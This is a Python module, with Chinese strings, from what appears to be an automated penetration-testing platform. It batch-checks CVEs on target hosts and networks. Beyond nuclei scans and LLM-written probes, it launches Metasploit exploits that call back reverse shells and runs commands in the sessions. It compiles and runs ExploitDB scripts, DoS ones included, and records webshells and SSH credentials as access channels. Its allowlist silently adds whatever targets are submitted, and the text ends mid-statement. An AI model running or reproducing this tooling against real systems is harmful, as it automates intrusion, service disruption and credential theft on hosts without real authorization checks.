from __future__ import annotations

import asyncio
import base64
import csv
import hashlib
import ipaddress
import json
import os
import re
import secrets
import shlex
import time
from pathlib import Path
from typing import Any

from . import access_hosts, config, guard, payloads
from .kali import kali
from .runtime_settings import runtime

try:
    from . import cve_db
except Exception:
    cve_db = None

try:
    from . import payload_index
except Exception:
    payload_index = None

DATA = Path(config.settings.data_dir) / "batches"
REPORTS = Path(config.settings.data_dir) / "reports"

TPL_ROOT = "/data/nuclei-templates"
_ACTIVE: dict[str, dict] = {}
_LOCK = asyncio.Lock()

STATE_LABEL = {
    "yes": "可利用",
    "no": "已修复/未命中",
    "unknown": "无法确认",
    "unreachable": "目标不可达",
    "skip": "未测试",
}

_CVE_RE = re.compile(r"CVE-\d{4}-\d{4,}", re.I)
_COMMON_PORTS = (80, 443, 8080, 8000, 8443, 8009, 22, 445, 3389, 3306, 5432, 6379, 9200, 8081)

def new_id() -> str:
    return time.strftime("b%Y%m%d%H%M%S") + "-" + secrets.token_hex(3)

def _path(bid: str) -> Path:
    DATA.mkdir(parents=True, exist_ok=True)
    return DATA / f"{bid}.json"

def _save(b: dict) -> None:
    b["updated_at"] = time.strftime("%Y-%m-%d %H:%M:%S")
    if len(b.get("log") or []) > 600:
        b["log"] = b["log"][-600:]
    try:
        _path(b["id"]).write_text(json.dumps(b, ensure_ascii=False, indent=1), encoding="utf-8")
    except OSError:
        pass

def get(bid: str) -> dict | None:
    b = _ACTIVE.get(bid)
    if b:
        return b
    p = _path(bid)
    if not p.is_file():
        return None
    try:
        return json.loads(p.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return None

def list_batches(limit: int = 30) -> list[dict]:
    DATA.mkdir(parents=True, exist_ok=True)
    rows = []
    for p in sorted(DATA.glob("b*.json"), reverse=True)[:limit]:
        try:
            b = json.loads(p.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            continue
        rows.append({
            "id": b.get("id"),
            "status": b.get("status"),
            "created_at": b.get("created_at"),
            "cves": b.get("cves") or [],
            "targets": len(b.get("targets") or []),
            "stats": b.get("stats") or {},
        })
    return rows

def _emit(b: dict, text: str, level: str = "info") -> None:
    b.setdefault("log", []).append({
        "t": time.strftime("%H:%M:%S"), "level": level, "text": text,
    })

def parse_cves(text: str) -> tuple[list[str], list[str]]:
    found: list[str] = []
    bad: list[str] = []
    for raw in re.split(r"[\s,;，；、]+", str(text or "")):
        item = raw.strip().upper()
        if not item:
            continue
        m = _CVE_RE.fullmatch(item)
        if not m:
            if re.search(r"\d{4}", item):
                bad.append(raw.strip())
            continue
        if item not in found:
            found.append(item)
    return found, bad

def normalize_target(raw: str) -> str:
    t = str(raw or "").strip().strip('",\'')
    if not t or t.startswith("#") or t.startswith("//"):
        return ""
    if "://" in t:
        host = guard.extract_host(t)
        if not host:
            return ""
        m = re.search(r"://[^/]+:(\d{1,5})", t)
        return f"{host}:{m.group(1)}" if m else host
    t = t.split("/")[0] if t.count("/") == 1 and ":" not in t.split("/")[0] else t
    if t.startswith("."):
        t = t[1:]
    m = re.fullmatch(r"([^:]+):(\d{1,5})", t)
    if m and not t.startswith("["):
        return f"{m.group(1)}:{m.group(2)}"
    return t

def _split_host_port(t: str) -> tuple[str, int | None]:
    raw = str(t or "").strip()
    m = re.fullmatch(r"([^:]+):(\d{1,5})", raw)
    if m and not raw.startswith("["):
        try:
            return m.group(1), int(m.group(2))
        except ValueError:
            return raw, None
    return raw, None

def parse_targets(text: str, *, max_hosts: int = 512) -> dict:
    targets: list[str] = []
    invalid: list[str] = []
    expanded_cidr: list[str] = []
    for line in str(text or "").splitlines():
        sline = line.strip()
        if not sline or sline.startswith("#") or sline.startswith("//"):
            continue
        for raw in re.split(r"[\s,;，；、|\t]+", sline):
            raw = raw.strip().strip("`\"'")
            if not raw or raw.startswith("#"):
                continue
            if raw.count("/") == 1:
                try:
                    net = ipaddress.ip_network(raw, strict=False)
                except ValueError:
                    invalid.append(raw)
                    continue
                if net.num_addresses - 2 > 256:
                    invalid.append(f"{raw}（网段过大，请拆成 /24 或更小）")
                    continue
                hosts = [str(a) for a in net.hosts()] or [str(net.network_address)]
                for h in hosts:
                    if h not in targets:
                        targets.append(h)
                        expanded_cidr.append(h)
                continue
            t = normalize_target(raw)
            if not t:
                invalid.append(raw)
                continue
            if t not in targets:
                targets.append(t)
            if len(targets) > max_hosts:
                invalid.append(f"超过单批 {max_hosts} 台上限，其余已忽略")
                return {"targets": targets, "invalid": invalid, "from_cidr": expanded_cidr}
    return {"targets": targets, "invalid": invalid, "from_cidr": expanded_cidr}

def ensure_allowlist(targets: list[str]) -> dict:
    cur = list(runtime.allowlist)
    res = guard.expand_allow_targets(targets, cur, subdomains=True, c_segment=False)
    merged = cur + list(res.get("added") or [])
    if res.get("added"):
        runtime.update({"allowlist": merged})
    return {
        "added": res.get("added") or [],
        "skipped": res.get("skipped") or [],
        "blocked": res.get("blocked") or [],
        "warnings": res.get("warnings") or [],
        "allowlist": runtime.allowlist,
    }

def _urls_for(host: str, port: int | None) -> list[str]:
    if port in (443, 8443):
        return [f"https://{host}:{port}", f"http://{host}:{port}"]
    if port:
        if port in (80, 8080, 8000, 8009, 8081):
            return [f"http://{host}:{port}", f"https://{host}:{port}"]
        return [f"http://{host}:{port}"]
    return [f"https://{host}", f"http://{host}"]

_ALIVE_PY = """
import socket, sys
host = sys.argv[1]
ports = [int(x) for x in sys.argv[2].split(',')]
for p in ports:
    s = socket.socket()
    s.settimeout(1.5)
    try:
        s.connect((host, p))
        print('TCP:%d' % p)
        break
    except Exception:
        continue
    finally:
        s.close()
"""

async def _probe_alive(host: str) -> dict:
    plain, port_hint = _split_host_port(host)
    h = shlex.quote(plain)
    ports = ",".join(str(p) for p in (_COMMON_PORTS if not port_hint else (port_hint,)))
    py_b64 = base64.b64encode(_ALIVE_PY.encode("utf-8")).decode("ascii")
    cmd = (
        f"ping -c 2 -W 2 {h} >/dev/null 2>&1 && echo ICMP"
        f" || (echo {py_b64} | base64 -d | timeout 40 python3 - {h} {ports})"
    )
    try:
        out = await kali.run_simple(cmd, timeout=90)
    except Exception as e:
        return {"alive": False, "via": "", "port": None, "error": f"{type(e).__name__}: {e}"}
    text = (out or "").strip()
    m = re.search(r"TCP:(\d+)", text)
    if m:
        return {"alive": True, "via": "tcp", "port": int(m.group(1))}
    if "ICMP" in text:
        return {"alive": True, "via": "icmp", "port": port_hint}
    return {"alive": False, "via": "", "port": None}

async def _find_template(cve: str) -> str:
    cmd = f"find {TPL_ROOT} -iname {shlex.quote(cve + '.yaml')} 2>/dev/null | head -3"
    try:
        out = await kali.run_simple(cmd, timeout=25)
    except Exception:
        return ""
    for line in (out or "").splitlines():
        line = line.strip()
        if line.endswith(".yaml"):
            return line
    return ""

async def _nuclei_probe(cve: str, tpl: str, url: str) -> dict:
    cmd = (
        f"nuclei -u {shlex.quote(url)} -t {shlex.quote(tpl)} -silent -jsonl -nc"
        " -timeout 8 -rl 20 -retries 0 < /dev/null 2>/dev/null"
    )
    try:
        out = await kali.run_simple(cmd, timeout=120)
    except Exception as e:
        return {"state": "unknown", "evidence": [f"nuclei 执行失败：{type(e).__name__}: {e}"], "value": ""}
    hits = []
    for line in (out or "").splitlines():
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            continue
        hits.append(str(row.get("matched-at") or row.get("host") or url))
        if row.get("extracted-results"):
            hits.append("提取：" + ", ".join(str(x) for x in row["extracted-results"])[:200])
    if hits:
        return {"state": "yes", "evidence": hits[:4], "value": ""}
    return {"state": "no", "evidence": [f"nuclei 模板 {cve} 无命中"], "value": ""}

def _parse_probe_output(out: str) -> dict:
    state = "unknown"
    locked = False
    evidence: list[str] = []
    value = ""
    access: dict[str, str] = {}
    for line in (out or "").splitlines():
        line = line.strip()
        if line.startswith("PT_STATE="):
            s = line.split("=", 1)[1].strip().lower()
            if s in ("yes", "no", "unknown") and not locked:
                state = s
                locked = s in ("yes", "no")
        elif line.startswith("PT_EVIDENCE="):
            evidence.append(line.split("=", 1)[1].strip()[:300])
        elif line.startswith("PT_VALUE="):
            value = line.split("=", 1)[1].strip()[:400]
        elif line.startswith("PT_ACCESS="):
            body = line.split("=", 1)[1].strip()
            for pair in body.split(";"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    access[k.strip()] = v.strip()
    return {"state": state, "evidence": evidence[:6], "value": value, "access": access}

async def _run_script(script: str, host: str, port: int | None, url: str) -> dict:
    digest = hashlib.sha1(script.encode("utf-8")).hexdigest()[:10]
    remote = f"/tmp/pt_probe_{digest}.sh"
    b64 = base64.b64encode(script.encode("utf-8")).decode("ascii")
    args = " ".join(shlex.quote(x) for x in (host, str(port or ""), url))
    cmd = (
        f"echo {b64} | base64 -d > {remote} && chmod +x {remote} &&"
        f" timeout 120 bash {remote} {args} < /dev/null 2>&1 | head -c 8000"
    )
    try:
        out = await kali.run_simple(cmd, timeout=180)
    except Exception as e:
        return {"state": "unknown", "evidence": [f"探针执行失败：{type(e).__name__}: {e}"], "value": "", "access": {}}
    res = _parse_probe_output(out or "")
    if not res["evidence"] and out:
        res["evidence"] = [str(out).strip()[:300]]
    return res

async def _template_desc(cve: str) -> str:
    tpl = await _find_template(cve)
    if not tpl:
        return ""
    try:
        out = await kali.run_simple(f"head -c 4000 {shlex.quote(tpl)}", timeout=25)
    except Exception:
        return ""
    return (out or "").strip()[:1500]

async def _draft_payload(cve: str, refs: list[str] | None = None) -> dict | None:
    item = {"id": cve.upper(), "severity": "", "cvss": "", "products": [], "desc": ""}
    if cve_db is not None:
        try:
            info = cve_db.lookup_any(cve)
        except Exception:
            info = {"ok": False, "items": []}
        if info.get("ok") and info.get("items"):
            item = info["items"][0]
        else:
            item["desc"] = await _template_desc(cve)
    else:
        item["desc"] = await _template_desc(cve)
    try:
        from openai import AsyncOpenAI
    except ImportError:
        return None
    provider = runtime.active_provider()
    if not provider.get("api_key"):
        return None
    system = (
        "你是授权渗透测试的 PoC 工程师。只输出一个 bash 脚本，不要解释。"
        "脚本必须只做无破坏的存活性与存在性判定：不写文件、不建用户、不改配置、不执行远程命令、不发起爆破。"
        "必需输出协议："
        "PT_STATE=yes 或 no 或 unknown；"
        "PT_EVIDENCE=关键响应片段（可多行）；"
        "若拿到可直接复用的访问通道，再加一行 PT_ACCESS=kind=webshell;url=...;param=cmd 或 kind=ssh;host=...;port=22;username=...;password=...；"
        "若读到敏感数据，加一行 PT_VALUE=说明。"
        "参数：$1 主机，$2 端口，$3 完整 URL（可能为空）。只用 kali 自带工具：curl、nmap、dig、openssl、python3。"
    )
    user = (
        f"漏洞：{item['id']}（{item.get('severity') or '未知'}，CVSS {item.get('cvss')}）\n"
        f"产品：{', '.join(item.get('products') or [])[:200]}\n"
        f"描述：{item.get('desc') or ''}\n"
    )
    if refs:
        user += "可参考的公开资料（只当线索，不要照搬整段利用代码）：\n" + "\n".join(f"- {r}" for r in refs[:6]) + "\n"
    user += "\n写一个能判定该目标是否存在此漏洞的 bash 探针。"
    try:
        client = AsyncOpenAI(
            base_url=provider["base_url"], api_key=provider["api_key"], timeout=90,
        )
        resp = await client.chat.completions.create(
            model=provider.get("model") or config.settings.llm_model,
            messages=[{"role": "system", "content": system}, {"role": "user", "content": user}],
            temperature=0.1,
        )
        text = (resp.choices[0].message.content or "").strip()
    except Exception:
        return None
    m = re.search(r"```(?:bash|sh)?\s*\n(.*?)```", text, re.S)
    script = (m.group(1) if m else text).strip()
    if "PT_STATE=" not in script or len(script) < 40:
        return None
    if re.search(r"\b(rm\s+-rf|mkfs|shutdown|reboot|useradd|passwd\s+\w+)\b", script):
        return None
    meta = payloads.save_draft(cve, f"{cve} AI 现写探针", script, notes="批量复验时由模型现写，只做存在性判定")
    return meta

async def _msf_modules_for(cve: str) -> list[str]:
    m = _CVE_RE.search(cve or "")
    if not m:
        return []
    tail = m.group(0).upper().split("-", 1)[1]
    cmd = (
        f"grep -rl -- \"'{tail}'\" /usr/share/metasploit-framework/modules 2>/dev/null "
        "| grep -E '/(exploits?|auxiliary)/' | head -14"
    )
    try:
        out = await kali.run_simple(cmd, timeout=45)
    except Exception:
        return []
    mods: list[str] = []
    for line in (out or "").splitlines():
        p = line.strip()
        i = p.find("/modules/")
        if i < 0:
            continue
        rel = p[i + len("/modules/"):]
        if rel.endswith(".rb"):
            rel = rel[:-3]
        rel = rel.replace("exploits/", "exploit/", 1) if rel.startswith("exploits/") else rel
        if rel and rel not in mods:
            mods.append(rel)
    return mods

_MSF_YES = re.compile(r"likely\s+vulnerable|appears\s+to\s+be\s+vulnerable|is\s+vulnerable|vulnerable\s*:", re.I)
_MSF_NO = re.compile(r"not\s+vulnerable|no\s+vulnerable|does\s+not\s+appear|not\s+running|connection\s+refused|no\s+response", re.I)

async def _msf_console(client, script: str, wait: int = 45) -> str:
    cid = await asyncio.to_thread(client.console_create)
    buf: list[str] = []
    try:
        await asyncio.to_thread(client.console_write, cid, script)
        deadline = time.time() + max(10, wait)
        idle = 0
        while time.time() < deadline:
            await asyncio.sleep(1.2)
            r = await asyncio.to_thread(client.console_read, cid)
            data = str(r.get("data") or "")
            if data:
                buf.append(data)
                idle = 0
            else:
                idle += 1
            if not r.get("busy") and idle >= 2:
                break
    finally:
        try:
            await asyncio.to_thread(client.console_destroy, cid)
        except Exception:
            pass
    return "".join(buf)

async def _msf_probe(cve: str, module: str, host: str, port: int | None) -> dict:
    empty = {"state": "unknown", "evidence": [], "value": "", "access": {}}
    try:
        from . import msf
    except Exception:
        return {**empty, "evidence": ["本机未启用 MSF 模块，跳过该级判定"]}
    if not msf.available():
        return {**empty, "evidence": ["MSF 已关闭（msf_enabled），跳过该级判定"]}
    if "/" not in module:
        return {**empty, "evidence": [f"MSF 模块路径不合法：{module}"]}
    try:
        client = await msf.ensure_client()
    except Exception as e:
        return {**empty, "evidence": [f"MSF 未就绪：{type(e).__name__}: {e}"]}
    mtype, name = module.split("/", 1)
    where = f"{module} @ {host}{':' + str(port) if port else ''}"
    if mtype == "exploit":
        opts: dict[str, str] = {"RHOSTS": host}
        if port:
            opts["RPORT"] = str(int(port))
        try:
            res = await asyncio.to_thread(client.module_check, mtype, name, opts, 60)
        except Exception as e:
            return {**empty, "evidence": [f"msf check {where} 未完成：{type(e).__name__}: {e}"]}
        code = str(res.get("code") or res.get("check_state") or "").strip().lower()
        msg = str(res.get("message") or res.get("reason") or "").strip()[:400]
        ev = [f"msf check {where}", f"结论：{code or '-'}", msg or "无附加信息"]
        if code == "vulnerable":
            return {"state": "yes", "evidence": ev,
                    "value": f"MSF 模块 {module} 非破坏性 check 判定 vulnerable",
                    "access": {"kind": "vuln", "host": host, "port": port or 0}}
        if code in ("safe", "not vulnerable", "not-vulnerable"):
            return {"state": "no", "evidence": ev, "value": "", "access": {}}
        return {"state": "unknown", "evidence": ev, "value": "", "access": {}}
    cmds = [f"use {mtype}/{name}"]
    try:
        known = await asyncio.to_thread(client.module_options, mtype, name)
    except Exception:
        known = {}
    keys = set(known.keys()) if isinstance(known, dict) else set()
    cmds.append(f"set RHOSTS {host}")
    if "THREADS" in keys:
        cmds.append("set THREADS 1")
    if port and "RPORT" in keys:
        cmds.append(f"set RPORT {int(port)}")
    if "SSL" in keys:
        cmds.append("set SSL false")
    if "TARGETURI" in keys:
        cmds.append("set TARGETURI /")
    cmds += ["run", "sleep 3", "exit"]
    try:
        out = await _msf_console(client, "\n".join(cmds), wait=45)
    except Exception as e:
        return {**empty, "evidence": [f"msf 控制台执行 {where} 失败：{type(e).__name__}: {e}"]}
    tail = "\n".join([x for x in out.splitlines() if x.strip()][-12:])[:1200]
    ev = [f"msf run {where}", tail or "无输出"]
    if _MSF_NO.search(out):
        return {"state": "no", "evidence": ev, "value": "", "access": {}}
    if _MSF_YES.search(out):
        return {"state": "yes", "evidence": ev,
                "value": f"MSF 扫描模块 {module} 判定目标存在该漏洞",
                "access": {"kind": "vuln", "host": host, "port": port or 0}}
    return {"state": "unknown", "evidence": ev, "value": "", "access": {}}

def _index_rec(cve: str) -> dict:
    if payload_index is None:
        return {}
    try:
        payload_index.ensure()
        if not payload_index.available():
            return {}
        return payload_index.get(cve) or {}
    except Exception:
        return {}

def _index_refs(rec: dict) -> list[str]:
    refs: list[str] = []
    for e in (rec.get("edb") or [])[:2]:
        if not isinstance(e, dict):
            continue
        refs.append(
            f"ExploitDB {e.get('id')} {e.get('desc') or ''}"
            f"（{e.get('path') or ''}，verified={e.get('verified') or '?'}）"
        )
    for p in (rec.get("poc") or [])[:2]:
        if not isinstance(p, dict):
            continue
        refs.append(f"公开 PoC {p.get('repo') or ''} {p.get('url') or ''}（星 {p.get('stars') or 0}）")
    return [r[:220] for r in refs]

_EXPLOIT_FAIL = re.compile(
    r"not vulnerable|no session|exploit failed|failed to|connection refused|timed out|no route to host",
    re.I,
)
_EDB_ROOT = "/usr/share/exploitdb/exploits"

def _edb_target(entry: dict) -> tuple[str, str]:
    p = str(entry.get("path") or "").strip()
    if not p:
        return "", ""
    rel = p[len("exploits/"):] if p.startswith("exploits/") else p
    return os.path.join(_EDB_ROOT, rel), os.path.splitext(rel)[1].lower()

def _parse_exploit_output(out: str, host: str = "") -> dict:
    text = str(out or "")
    ev = [x.strip()[:300] for x in text.splitlines() if x.strip()][-10:]
    has_host = bool(host) and host in text
    strong = re.search(r"session \d+ opened|meterpreter session|nt authority\\\\system|/etc/shadow|root:x:0:0:|uid=0\(root\)", text, re.I)
    weak = re.search(r"\bexploited\b|successfully exploited|pwned|target is vulnerable|rce success", text, re.I)
    if strong and (has_host or "session" in text.lower() or "/etc/shadow" in text):
        val = ""
        m = re.search(r"(nt authority\\\\system[^\n]{0,40}|root:x:0:0[^\n]{0,40}|uid=0\(root\)[^\n]{0,60})", text, re.I)
        if m:
            val = m.group(1).strip()
        return {"state": "yes", "evidence": ev or ["exploit 输出命中远端成功特征"], "value": val or "公开 exploit 复现成功",
                "access": {"kind": "vuln"}}
    if weak and has_host:
        return {"state": "yes", "evidence": ev or ["exploit 自报成功"], "value": "exploit 自报复现成功（见证据原文）",
                "access": {"kind": "vuln"}}
    return {"state": "unknown", "evidence": ev or ["exploit 无输出"], "value": "", "access": {}}

async def _msf_session_probe(client, sid: str) -> str:
    buf: list[str] = []
    try:
        await asyncio.to_thread(client.shell_write, sid, "id; whoami\n")
    except Exception:
        try:
            await asyncio.to_thread(client.meterpreter_write, sid, "shell\n")
        except Exception:
            return ""
    for _ in range(6):
        await asyncio.sleep(1.2)
        data = ""
        try:
            r = await asyncio.to_thread(client.shell_read, sid)
            data = str((r or {}).get("data") or "")
        except Exception:
            try:
                r = await asyncio.to_thread(client.meterpreter_read, sid)
                data = str((r or {}).get("data") or "")
            except Exception:
                break
        if data:
            buf.append(data)
            if "uid=" in data or "whoami" in data.lower():
                break
    return "".join(buf)[-800:]

async def _msf_exploit(module: str, host: str, port: int | None) -> dict:
    empty = {"state": "unknown", "evidence": [], "value": "", "access": {}}
    try:
        from . import msf
    except Exception:
        return {**empty, "evidence": ["未启用 MSF 模块"]}
    if not msf.available() or not module.startswith("exploit/") or "/" not in module:
        return empty
    try:
        client = await msf.ensure_client()
        before = {str(k) for k in ((await asyncio.to_thread(client.sessions)) or {})}
    except Exception as e:
        return {**empty, "evidence": [f"MSF 未就绪：{type(e).__name__}: {e}"]}
    lhost = ""
    try:
        out = await kali.run_simple("hostname -I 2>/dev/null | awk '{print $1}'", timeout=15)
        lhost = (out or "").strip().split()[0] if (out or "").strip() else ""
    except Exception:
        lhost = ""
    lport = 40000 + secrets.randbelow(2000)
    mtype, name = module.split("/", 1)
    opts: dict[str, str] = {"RHOSTS": host}
    if port:
        opts["RPORT"] = str(int(port))
    if lhost:
        opts["LHOST"] = lhost
        opts["LPORT"] = str(lport)
    where = f"{module} @ {host}{':' + str(port) if port else ''}"
    try:
        res = await asyncio.to_thread(client.module_execute, mtype, name, opts, 90)
    except Exception as e:
        return {**empty, "evidence": [f"msf {where} 执行失败：{type(e).__name__}: {e}"]}
    sid = str(res.get("session_id") or "")
    ev = [f"msf exploit {where}",
          "返回：" + json.dumps({k: res.get(k) for k in ("job_id", "uuid", "session_id", "error")},
                                ensure_ascii=False)[:300]]
    if not sid:
        for _ in range(18):
            await asyncio.sleep(1.5)
            try:
                now = await asyncio.to_thread(client.sessions)
            except Exception:
                now = {}
            fresh = [k for k in ((now or {}) or {}) if str(k) not in before]
            if fresh:
                sid = str(fresh[0])
                ev.append(f"回弹会话：session {sid}")
                break
    if not sid:
        state = "no" if _EXPLOIT_FAIL.search(str(res.get("error") or "")) else "unknown"
        return {"state": state, "evidence": ev, "value": "", "access": {}}
    probe = await _msf_session_probe(client, sid)
    if probe:
        ev.append("会话命令回显：" + probe.replace("\n", " ")[:300])
    if lport:
        ev.append(f"handler：{lhost or '-'}:{lport}")
    return {"state": "yes", "evidence": ev,
            "value": f"MSF {module} 回弹会话 session {sid}",
            "access": {"kind": "revshell", "shell_id": sid, "host": host, "port": port or 0}}

async def _edb_run(entry: dict, host: str, port: int | None, url: str) -> dict:
    eid = str(entry.get("id") or entry.get("path") or "x")[:24]
    abs_path, ext = _edb_target(entry)
    head = f"EDB {eid} {entry.get('desc') or ''}（{entry.get('path') or ''}）"
    if not abs_path:
        return {"state": "unknown", "evidence": [head + " 缺少路径"], "value": "", "access": {}}
    if ext in (".md", ".txt", ".html"):
        return {"state": "unknown", "evidence": [head + " 是文档型，无法直接执行"], "value": "", "access": {}}
    etype = str(entry.get("type") or "").lower()
    if etype in ("local", "hardware"):
        return {"state": "unknown",
                "evidence": [head + " 本地提权/硬件类脚本必须在目标主机上执行，远程批量阶段不落地；"
                                    "拿到会话后在维护列表里对该主机执行"], "value": "", "access": {}}
    tag = re.sub(r"[^0-9a-zA-Z_]", "_", eid)[:20] or "x"
    args = f"{shlex.quote(host)} {int(port or 0)} {shlex.quote(url or '')}"
    prep = f"test -f {shlex.quote(abs_path)}"
    if ext in (".c", ".cpp"):
        prep += f" && gcc -w -O2 -o /tmp/edb_{tag} {shlex.quote(abs_path)} -lpthread 2>/tmp/edb_{tag}.err"
        run = f"timeout 120 /tmp/edb_{tag} {args}"
    elif ext == ".py":
        run = f"timeout 120 python3 {shlex.quote(abs_path)} {args}"
    elif ext == ".rb":
        run = f"timeout 120 ruby {shlex.quote(abs_path)} {args}"
    elif ext in (".sh", ".bash"):
        run = f"timeout 120 bash {shlex.quote(abs_path)} {args}"
    elif ext == ".pl":
        run = f"timeout 120 perl {shlex.quote(abs_path)} {args}"
    else:
        return {"state": "unknown", "evidence": [head + f" 类型 {ext or '未知'} 不支持自动执行"], "value": "", "access": {}}
    cmd = (
        f"{prep} ; {run} < /dev/null 2>&1 | head -c 8000"
        f" ; echo '--- build stderr ---' ; tail -c 500 /tmp/edb_{tag}.err 2>/dev/null"
    )
    try:
        out = await kali.run_simple(cmd, timeout=200)
    except Exception as e:
        return {"state": "unknown", "evidence": [head + f" 执行异常：{type(e).__name__}: {e}"], "value": "", "access": {}}
    res = _parse_exploit_output(out or "", host)
    text = out or ""
    if ext == ".py" and "SyntaxError" in text:
        py_patch = (
            f"cp {shlex.quote(abs_path)} /tmp/edb_{tag}.py ; "
            f"(command -v 2to3 >/dev/null && 2to3 -w -n /tmp/edb_{tag}.py >/dev/null 2>&1) ; "
            f"timeout 120 python3 /tmp/edb_{tag}.py {args} < /dev/null 2>&1 | head -c 8000"
        )
        try:
            out2 = await kali.run_simple(py_patch, timeout=200)
        except Exception as e:
            out2 = f"2to3 重试失败：{type(e).__name__}: {e}"
        res2 = _parse_exploit_output(out2 or "", host)
        if res2["state"] == "yes":
            res = res2
        elif "SyntaxError" in (out2 or ""):
            py2 = (f"command -v python2 >/dev/null && timeout 120 python2 {shlex.quote(abs_path)} {args} "
                   f"< /dev/null 2>&1 | head -c 8000 || echo 'no python2'")
            try:
                out3 = await kali.run_simple(py2, timeout=200)
            except Exception as e:
                out3 = f"python2 重试失败：{type(e).__name__}: {e}"
            res3 = _parse_exploit_output(out3 or "", host)
            if res3["state"] == "yes":
                res = res3
            else:
                res["evidence"] = (res.get("evidence") or []) + [
                    "python3 语法不兼容，2to3 与 python2 均未跑通：" + (res3.get("evidence") or ["-"])[0]]
        else:
            res["evidence"] = (res.get("evidence") or []) + ["python3 语法不兼容，2to3 转换后重试：" + (res2.get("evidence") or ["-"])[0]]
    if ext == ".rb" and "Msf" in text and "NameError" in text:
        res["evidence"] = (res.get("evidence") or []) + ["这是 EDB 收录的 msf 模块版，需改用同级 MSF 模块执行"]
    res["evidence"] = [head] + (res.get("evidence") or [])
    return res

async def _exploit_stage(cve: str, b: dict, host: str, port: int | None, url: str) -> dict:
    empty = {"state": "unknown", "evidence": [], "value": "", "access": {}}
    rec = _index_rec(cve)
    mods = [str(m) for m in (rec.get("msf") or [])
            if str(m).startswith("exploit/") and "/local/" not in str(m)]
    if not mods:
        mods = [m for m in await _msf_modules_for(cve)
                if m.startswith("exploit/") and "/local/" not in m]
    for module in mods[:2]:
        _emit(b, f"{cve} 进入实际利用：msf {module}")
        res = await _msf_exploit(module, host, port)
        if res["state"] == "yes":
            return res
        if res.get("evidence"):
            empty["evidence"].extend(res["evidence"][:2])
    entries = [e for e in (rec.get("edb") or []) if isinstance(e, dict)]
    remote_entries = [e for e in entries if str(e.get("type") or "").lower() in ("remote", "webapps", "dos")]
    local_entries = [e for e in entries if str(e.get("type") or "").lower() in ("local", "hardware")]
    if local_entries and not remote_entries:
        empty["evidence"].append(
            f"{cve} 只有本地提权/硬件类脚本（EDB {', '.join(str(x.get('id')) for x in local_entries[:3])}），"
            "需先在目标上拿到执行权限才能用；本次只记录线索，不落地执行")
    if remote_entries:
        remote_entries.sort(key=lambda e: 0 if str(e.get("verified") or "") == "1" else 1)
        for e in remote_entries[:3]:
            _emit(b, f"{cve} 进入实际利用：EDB {e.get('id')}"
                     + ("（DoS 型）" if str(e.get("type") or "").lower() == "dos" else ""))
            res = await _edb_run(e, host, port, url)
            if res["state"] == "yes":
                return res
            if res.get("evidence"):
                empty["evidence"].extend(res["evidence"][:2])
    if not empty["evidence"]:
        empty["evidence"] = ["实利用阶段没有可执行的 exploit（只有 PoC/文档或已被判定不适用）"]
    return empty

async def _resolve_payload(cve: str, b: dict, cache: dict) -> dict | None:
    if cve in cache:
        return cache[cve]
    meta = payloads.get(cve)
    if meta:
        resolved = {
            "kind": "library" if meta.get("source") == "builtin" else "draft",
            "name": meta.get("name") or cve,
            "script": payloads.read_probe(meta),
            "cve": cve,
        }
        cache[cve] = resolved
        _emit(b, f"payload 命中本地库：{cve} → {resolved['name']}")
        return resolved
    tpl = await _find_template(cve)
    if tpl:
        resolved = {"kind": "nuclei", "name": f"nuclei 模板 {tpl.rsplit('/', 1)[-1]}", "template": tpl, "cve": cve}
        cache[cve] = resolved
        _emit(b, f"payload 命中 nuclei 模板：{cve} → {tpl}")
        return resolved
    rec = _index_rec(cve)
    if rec:
        _emit(b, f"{cve} 在线索引命中：EDB {len(rec.get('edb') or [])} / "
                f"nuclei {len(rec.get('nuc') or [])} / MSF {len(rec.get('msf') or [])} / "
                f"PoC {len(rec.get('poc') or [])}")
    mods = [str(x) for x in (rec.get("msf") or []) if str(x).strip()]
    if not mods:
        mods = await _msf_modules_for(cve)
    if mods:
        resolved = {"kind": "msf", "name": f"msf {mods[0]}", "module": mods[0], "modules": mods, "cve": cve}
        cache[cve] = resolved
        _emit(b, f"payload 命中 MSF 模块：{cve} → {mods[0]}（共 {len(mods)} 个可用）")
        return resolved
    refs = _index_refs(rec)
    if refs:
        _emit(b, f"{cve} 用在线索引线索写探针（{len(refs)} 条参考）")
    _emit(b, f"没有现成 payload，正在现写：{cve}")
    meta = await _draft_payload(cve, refs)
    if not meta:
        cache[cve] = None
        _emit(b, f"{cve} 现写失败，标记无法验证", "warn")
        return None
    tag = f"（参考 {refs[0][:40]}）" if refs else ""
    resolved = {"kind": "draft", "name": (meta.get("name") or cve) + tag,
                "script": payloads.read_probe(meta), "cve": cve, "refs": refs}
    cache[cve] = resolved
    _emit(b, f"现写完成并已存入 payload 库：{cve}")
    return resolved

def _patch_hint(cve: str, host: str, port: int | None, kind: str) -> str:
    target = f"{cve} @ {host}{':' + str(port) if port else ''}"
    if kind == "revshell":
        head = "先收口会话再修：确认该会话是否为本次授权测试所用，修复后立即停用。"
    else:
        head = "本条只记录可利用证据，未在目标上落地持久化，修复不需要先清理。"
    lanes = (
        "修复口径：Windows 打对应安全累积更新（按 MS 公告的 KB 号，例如 SMB/RDP 类同时关闭 SMBv1、开启 RDP NLA 与网络级认证）；"
        "Linux 升级内核与发行版安全源补丁（apt/yum update 后重启生效）；Web/中间件把组件升级到公告修复版本，并加 WAF/白名单收口面。"
        "修复方式在维护列表该条目里二选一：自动修复=控制台按该条通道代执行补丁与收口动作并回显结果；"
        "手动修复=按本条口径出工单，客户自己排期处理。"
    )
    return (f"{head}{lanes}修完用同一条编号复测留痕：verify {cve} {host}"
            + (f"（端口 {port}）" if port else "") + "，复测结论会覆盖回该资产的证据链。")

def _register_value(b: dict, row: dict, host: str, access: dict, value: str) -> dict:
    if not access and not value:
        return {}
    kind = str(access.get("kind") or "").strip().lower()
    url = access.get("url") or access.get("ws_url") or row.get("url") or ""
    if kind not in ("ssh", "winrm", "webshell", "revshell", "vuln"):
        if url and access.get("param"):
            kind = "webshell"
        elif access.get("password") and access.get("username"):
            kind = "ssh"
        elif access.get("shell_id"):
            kind = "revshell"
        elif url:
            kind = "vuln"
        else:
            kind = "vuln"
    port = int(access["port"]) if str(access.get("port") or "").isdigit() else (row.get("port") or None)
    notes = (f"批量复验 {row.get('cve')} 命中，证据：{'；'.join(row.get('evidence') or [])[:200]}"
